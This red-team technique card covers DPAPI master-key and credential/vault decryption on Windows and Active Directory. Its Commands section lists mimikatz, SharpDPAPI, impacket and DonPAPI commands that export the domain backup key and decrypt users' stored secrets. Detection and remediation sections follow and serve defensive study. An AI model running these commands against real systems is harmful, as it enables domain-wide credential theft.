---
id: CA-DPAPI-DECRYPT
title: "DPAPI Master-Key & Credential/Vault Decryption"
category: credential-access
attack: ["T1555.004", "T1555.003"]
platforms: ["windows", "ad"]
tags: ["dpapi", "masterkey", "backupkey", "sharpdpapi", "mimikatz"]
tools: ["mimikatz", "SharpDPAPI", "impacket", "DonPAPI"]
risk: medium
---
# DPAPI Master-Key & Credential/Vault Decryption

> **ATT&CK:** T1555.004, T1555.003 · **Category:** Credential Access · **Platforms:** windows, ad · **OPSEC risk:** medium

## Overview

The Windows Data Protection API (DPAPI) encrypts user secrets (Credential Manager blobs, Vault, browser AES keys, RDP/Wi-Fi/scheduled-task creds) under a per-user master key derived from the account password. With a user-context foothold you decrypt that master key (via the password or NTLM hash) and unwrap the blobs; as Domain Admin you instead export the domain DPAPI backup key once and decrypt every user's master keys domain-wide. This recovers plaintext secrets that otherwise never touch LSASS.

## Commands

```bash
# Decrypt a user master key with the account password; the resulting key unwraps that user's DPAPI blobs.
mimikatz.exe "dpapi::masterkey /in:C:\Users\<USER>\AppData\Roaming\Microsoft\Protect\<SID>\<GUID> /password:<PASSWORD>" exit
# As Domain Admin, export the domain DPAPI backup (.pvk) key once; it decrypts every user's master keys across the domain.
mimikatz.exe "lsadump::backupkeys /system:<DC_FQDN> /export" exit
# Enumerate and (where keys are available) decrypt the current user's Credential, Vault and RDP DPAPI blobs.
SharpDPAPI.exe triage
# Decrypt all users' stored credentials offline using the exported domain backup key.
SharpDPAPI.exe credentials /pvk:<BACKUP_KEY.pvk>
# Offline (cross-platform) master-key decryption from looted files, no agent on the host.
impacket-dpapi masterkey -file <MASTERKEY_FILE> -sid <SID> -password <PASSWORD>
# Unwrap a specific Credential Manager blob with the decrypted master key.
impacket-dpapi credential -file <CREDENTIAL_FILE> -key 0x<DECRYPTED_MASTERKEY>
# Remotely harvest and decrypt DPAPI secrets across one or many hosts in a single run (add --fetch-pvk with DA to pull the domain backup key).
donpapi collect -t <TARGET> -u <USER> -p <PASSWORD> -d <DOMAIN>
```

## Detection & OPSEC

The decryption itself is offline and emits no host telemetry, so the signal is in collection and key retrieval. Non-browser/non-system processes reading %APPDATA%\Microsoft\Protect, \Microsoft\Credentials and \Microsoft\Vault trigger Sysmon EID 11 / FIM and modern EDR DPAPI-access rules. Pulling the domain backup key via lsadump::backupkeys uses the BackupKey Remote Protocol (MS-BKRP) RPC to a DC over the \pipe\protected_storage endpoint; that key is stored in LSA secrets (G$BCKUPKEY_*), not a directory object, so it is poorly covered by Directory Service object-access auditing (Event 4662), and detection instead leans on MS-BKRP/RPC named-pipe telemetry plus the privileged (type-0) logon to the DC. mimikatz and SharpDPAPI are heavily AV/EDR-signatured. Remote tools (SharpDPAPI over SMB, DonPAPI) add 4624 type-3 logons and 5145 share access. Local user-context triage is quiet; backup-key extraction is loud.

## Remediation

Deploy Credential Guard and prefer phishing-resistant, hardware-backed auth (Windows Hello for Business / FIDO2) so fewer secrets are DPAPI-protected. Treat the domain DPAPI backup key as a tier-0 secret: restrict DC access and recognise that rotating it re-keys every user master key, so protection beats reliance on rotation. Enforce strong user passwords (user master keys derive from them). Alert on MS-BKRP BackupKey RPC retrieval and anomalous privileged logons to DCs, LSASS handle opens by unknown processes, and non-browser processes reading the Protect/Credentials/Vault directories.

## References

- https://attack.mitre.org/techniques/T1555/004/
- https://github.com/GhostPack/SharpDPAPI
- https://github.com/login-securite/DonPAPI

